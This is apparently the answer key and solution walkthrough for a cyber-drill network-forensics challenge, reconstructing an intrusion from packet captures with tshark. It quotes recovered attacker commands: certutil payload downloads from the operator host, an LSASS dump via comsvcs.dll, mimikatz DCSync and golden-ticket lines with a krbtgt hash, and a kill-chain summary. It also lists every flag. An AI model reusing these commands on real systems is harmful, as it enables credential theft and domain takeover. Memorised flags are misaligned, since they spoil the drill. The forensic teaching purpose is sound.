# Solutions — 07 · Network

> **National Cyber Drill 2026** — Network category (BGD e-GOV CIRT)
>
> **Toolkit:** `tshark` · `capinfos` · `python3` · `strings`
>
> **Lab:** run everything in the Kali container. The two captures are mounted
> read-only at `/root/problem/07-network/`; all extracted artifacts are written
> to `/root/workspace/07-network/` (host `lab/workspace/07-network/`).

All ten answers come from one intrusion against the IIS web server
**192.168.0.20** (NexusPortal, app on TCP **8080**) and the domain controller
**192.168.0.30** (`AD-DC01.ad.lab.test`). The operator's own machine is
**10.10.0.2**. Set `P=/root/problem/07-network` for the commands below.

## Index

| # | Challenge | Flag |
|:-:|:--|:--|
| 1 | [A Crowd at the Door](#1--a-crowd-at-the-door) | `NCD2026{192.168.0.101}` |
| 2 | [The Forgotten Handshake](#2--the-forgotten-handshake) | `NCD2026{__CSRFTOKEN}` |
| 3 | [Know Your Tools](#3--know-your-tools) | `NCD2026{gobuster/3.8.2}` |
| 4 | [Two Doors, One House](#4--two-doors-one-house) | `NCD2026{8081}` |
| 5 | [Denied, Then Done](#5--denied-then-done) | `NCD2026{C:\Users\Public\gp2.exe_V1.0}` |
| 6 | [Memory Has a Price](#6--memory-has-a-price) | `NCD2026{comsvcs.dll_MiniDump}` |
| 7 | [Pulling the Vault](#7--pulling-the-vault) | `NCD2026{krbtgt}` |
| 8 | [Forging the Master Key](#8--forging-the-master-key) | `NCD2026{c40c3217ae15e48fa1320ce990525fdc}` |
| 9 | [Crossing the Hallway](#9--crossing-the-hallway) | `NCD2026{C:\Windows\Temp\beacon.exe}` |
| 10 | [The Patient Whisper](#10--the-patient-whisper) | `NCD2026{10.10.0.2:8000}` |

---

### Step 0 — Orient

**Command**
```bash
tshark -r $P/IIS_Traffic_NCD.pcapng -q -z conv,ip | head
tshark -r $P/IIS_Traffic_NCD.pcapng -Y "http.request && ip.dst==192.168.0.20" \
  -T fields -e ip.src -e http.user_agent | sort | uniq -c | sort -rn | head
```

**Expected output (key rows)**
```
192.168.0.101 <-> 192.168.0.20  286635 frames   (noise cannon)
10.10.0.2     <-> 192.168.0.20   97848 frames   (operator infra)
 13841 10.10.0.2     gobuster/3.8.2
  5466 192.168.0.101 Nmap Scripting Engine
  5325 192.168.0.101 sqlmap/1.7          (+ python-requests, curl, Go-http-client)
```

Three actors: **192.168.0.101** fires every scanner, **10.10.0.2** runs gobuster
recon and later serves tooling, **192.168.0.103** is a normal browser.

---

## 1 · A Crowd at the Door

Every source looks dangerous, but only one turned noise into execution. The
`/pub/sh.aspx` web shell is the proof: `192.168.0.101` POSTed commands and got
**6040 × HTTP 200** back with real output.

### Flag
```
NCD2026{192.168.0.101}
```

**Command**
```bash
tshark -r $P/IIS_Traffic_NCD.pcapng -Y "http.request.uri==\"/pub/sh.aspx\"" \
  -T fields -e ip.src -e http.request.method | sort | uniq -c
tshark -r $P/IIS_Traffic_NCD.pcapng \
  -Y "http.response && http.request.uri==\"/pub/sh.aspx\"" \
  -T fields -e ip.dst -e http.response.code | sort | uniq -c
```

**Expected output**
```
  681 192.168.0.101 GET
 6494 192.168.0.101 POST
 6040 192.168.0.101 200        <- working shell, command output returned
```

The other "dangerous" hosts (10.10.0.2 gobuster, 192.168.0.103 browser) never
obtained a shell.

---

## 2 · The Forgotten Handshake

The legacy endpoint `/Legacy/Status.aspx` takes a client field and deserializes
it before validation. The tell is the 500 storm — **10,940 server errors** on
that one endpoint — and the field key sent each time.

### Flag
```
NCD2026{__CSRFTOKEN}
```

**Command**
```bash
tshark -r $P/IIS_Traffic_NCD.pcapng \
  -Y "http.request.uri==\"/Legacy/Status.aspx\" && http.request.method==\"POST\"" \
  -T fields -e urlencoded-form.key | sort | uniq -c
tshark -r $P/IIS_Traffic_NCD.pcapng \
  -Y "http.response && http.request.uri==\"/Legacy/Status.aspx\"" \
  -T fields -e http.response.code | sort | uniq -c
```

**Expected output**
```
11351 __CSRFTOKEN
10940 500        (deserialization failures)
  657 200        (successful gadget executions)
```

---

## 3 · Know Your Tools

Content discovery against one application path = `gobuster`, and it prints its
exact build in the User-Agent.

### Flag
```
NCD2026{gobuster/3.8.2}
```

**Command**
```bash
tshark -r $P/IIS_Traffic_NCD.pcapng -Y "http.request" \
  -T fields -e http.user_agent | sort | uniq -c | sort -rn | head -3
```

**Expected output**
```
13841 gobuster/3.8.2
 5466 Nmap Scripting Engine
 5388 python-requests/2.31.0
```

---

## 4 · Two Doors, One House

The operator's machine (10.10.0.2) runs two services. Looking only at
victim-initiated outbound SYNs separates them: **:8000** gets 206 small
check-ins (C2), **:8081** gets 14 larger pulls that actually delivered the
tooling (`GodPotato.exe`, `beacon.exe`) with `200 OK` + full PE bodies.

### Flag
```
NCD2026{8081}
```

**Command**
```bash
tshark -r $P/IIS_Traffic_NCD.pcapng \
  -Y "tcp.flags.syn==1 && tcp.flags.ack==0 && ip.src==192.168.0.20 && ip.dst==10.10.0.2" \
  -T fields -e tcp.dstport | sort | uniq -c
tshark -r $P/IIS_Traffic_NCD.pcapng -Y "http.request && ip.dst==10.10.0.2 && tcp.dstport==8081" \
  -T fields -e http.request.uri | sort | uniq -c
```

**Expected output**
```
 206 8000        (beacon check-ins)
  14 8081        (staging)
   2 GET /GodPotato.exe     -> 200, 57344 bytes
   2 GET /beacon.exe        -> 200, 16991232 bytes
```

---

## 5 · Denied, Then Done

The abuse tool is **GodPotato** (SeImpersonate → SYSTEM). The first copy was
pulled from the wrong port (`:8000`, the C2) and 404'd, so `gp.exe` failed. The
operator re-staged from `:8081` to `C:\Users\Public\gp2.exe`, and **that** binary
drove every subsequent privileged action (LSASS dump, DCSync, golden ticket,
beacon launch). Version `V1.0` (assembly `1.0.0.0` in the downloaded PE).

### Flag
```
NCD2026{C:\Users\Public\gp2.exe_V1.0}
```

**Command**
```bash
# recover the operator's real command channel: GET /pub/sh.aspx?c=<url-encoded cmd>
tshark -r $P/IIS_Traffic_NCD.pcapng \
  -Y "http.request && http.request.uri contains \"/pub/sh.aspx\"" \
  -T fields -e http.request.uri | sed "s/.*[?&]c=//" \
  | python3 -c "import sys,urllib.parse;[print(urllib.parse.unquote_plus(l.strip())) for l in sys.stdin]" \
  | awk "!seen[\$0]++" > /root/workspace/07-network/operator_commands.txt
grep -niE "GodPotato|gp2?\.exe" /root/workspace/07-network/operator_commands.txt
# which download succeeded?
tshark -r $P/IIS_Traffic_NCD.pcapng -Y "http.response && http.request.uri==\"/GodPotato.exe\"" \
  -T fields -e tcp.dstport -e http.response.code -e http.content_length | sort -u
```

**Expected output**
```
certutil -urlcache -f http://10.10.0.2:8000/GodPotato.exe C:\inetpub\NexusPortal\pub\gp.exe
...gp.exe -cmd "cmd /c whoami"          <- first try (8000 -> 404)
certutil -urlcache -f http://10.10.0.2:8081/GodPotato.exe C:\Users\Public\gp2.exe
...gp2.exe -cmd "cmd /c whoami"         <- winner, used for everything after
8000  404  0
8081  200  57344
```

---

## 6 · Memory Has a Price

The operator avoided dropping an obvious tool and abused a signed Windows binary.
The command was base64-wrapped into a staged batch (`d.bat`) written via
PowerShell `WriteAllBytes`; unwrap the base64 to reveal the LOLBin and its export.

### Flag
```
NCD2026{comsvcs.dll_MiniDump}
```

**Command**
```bash
grep -aoE "FromBase64String\(.[A-Za-z0-9+/=]+" /root/workspace/07-network/operator_commands.txt \
  | sed "s/.*String(.//" | while read b; do echo "$b" | base64 -d; echo; done | grep -iE "comsvcs|MiniDump"
```

**Expected output**
```
rundll32 C:\Windows\System32\comsvcs.dll, MiniDump %LPID% C:\inetpub\NexusPortal\pub\lsass.dmp full
```

(`%LPID%` is resolved from `tasklist` for `lsass.exe`; the dump is copied to
`/pub/lsass.txt` and exfiltrated over HTTP.)

---

## 7 · Pulling the Vault

The web server then speaks DRSUAPI (`DsGetNCChanges`) to the DC — a DCSync. The
staged batches run in order: `krbtgt.bat` first, then `admin.bat`, then
`all.bat`. The **first** replication pull targets **krbtgt**.

### Flag
```
NCD2026{krbtgt}
```

**Command**
```bash
# DCSync replication calls on the wire
tshark -r $P/AD_Traffic_NCD.pcapng -Y "drsuapi.opnum==3" \
  -T fields -e frame.number -e ip.src -e ip.dst | head
# order of the DCSync batches the operator ran
grep -aoE "FromBase64String\(.[A-Za-z0-9+/=]+" /root/workspace/07-network/operator_commands.txt \
  | sed "s/.*String(.//" | while read b; do echo "$b" | base64 -d; echo; done | grep -i "dcsync"
```

**Expected output**
```
490569  192.168.0.20 -> 192.168.0.30   (first DsGetNCChanges)
m.exe "...lsadump::dcsync /domain:ad.lab.test /user:krbtgt /dc:AD-DC01.ad.lab.test"   <- FIRST
m.exe "...lsadump::dcsync /domain:ad.lab.test /user:Administrator ..."
m.exe "...lsadump::dcsync /domain:ad.lab.test /all ..."
```

---

## 8 · Forging the Master Key

The krbtgt key never appears on the encrypted DRSUAPI channel, but the operator
pasted it into mimikatz `kerberos::golden`, and that command crossed the network
in cleartext over the `/pub/sh.aspx?c=` web-shell channel (and echoed in the
mimikatz output).

### Flag
```
NCD2026{c40c3217ae15e48fa1320ce990525fdc}
```

**Command**
```bash
grep -aoE "FromBase64String\(.[A-Za-z0-9+/=]+" /root/workspace/07-network/operator_commands.txt \
  | sed "s/.*String(.//" | while read b; do echo "$b" | base64 -d; echo; done | grep -i "golden"
```

**Expected output**
```
m.exe "kerberos::golden /user:fakeadmin /domain:ad.lab.test \
  /sid:S-1-5-21-4167721360-2129960306-1259609775 \
  /krbtgt:c40c3217ae15e48fa1320ce990525fdc /groups:512 /ptt" ...
```

---

## 9 · Crossing the Hallway

The implant is copied to the DC over the `C$` admin share and set to run. The
SMB2 Create reveals the destination path.

### Flag
```
NCD2026{C:\Windows\Temp\beacon.exe}
```

**Command**
```bash
tshark -r $P/AD_Traffic_NCD.pcapng \
  -Y "smb2.cmd==5 && smb2.filename contains \".exe\"" \
  -T fields -e ip.src -e smb2.tree -e smb2.filename | sort -u
```

**Expected output**
```
192.168.0.30  \\AD-DC01.ad.lab.test\C$  Windows\Temp\beacon.exe
```

→ `C:\Windows\Temp\beacon.exe`.

---

## 10 · The Patient Whisper

The implant `beacon.exe` reports home with steady check-ins using a malleable
HTTP profile (randomized `/scripts/.../*.js|php?param=` URIs, Chrome UA). The
callback is the service the victim repeatedly dials out to.

### Flag
```
NCD2026{10.10.0.2:8000}
```

**Command**
```bash
tshark -r $P/IIS_Traffic_NCD.pcapng \
  -Y "tcp.flags.syn==1 && tcp.flags.ack==0 && ip.src==192.168.0.20 && ip.dst==10.10.0.2 && tcp.dstport==8000" \
  | wc -l
tshark -r $P/IIS_Traffic_NCD.pcapng -Y "http.request && ip.dst==10.10.0.2 && tcp.dstport==8000" \
  -T fields -e http.request.method -e http.request.uri | head -3
```

**Expected output**
```
206                              (periodic check-ins)
POST /scripts/scripts?k=3w42699b16158
POST /scripts/scripts/scripts?w=609526045544  ...
```

---

### Notes

- Roles: victim web server `192.168.0.20` (NexusPortal on :8080), DC
  `192.168.0.30` (`AD-DC01.ad.lab.test`), operator `10.10.0.2`
  (staging `:8081`, C2 `:8000`). `192.168.0.101` is the loud multi-tool scanner,
  `192.168.0.103` a benign browser.
- Full kill chain: `__CSRFTOKEN` deserialization RCE → `/pub/sh.aspx` web shell →
  GodPotato SYSTEM → Defender off (`dis.ps1`) → comsvcs LSASS dump → mimikatz
  DCSync (krbtgt, Administrator, all) → golden ticket → implant pushed to the DC
  `C$` → beacon C2.
- The web shell's real command channel is the **GET `?c=`** parameter
  (url-decoded), not the POST body (which only held 10 early enum commands).
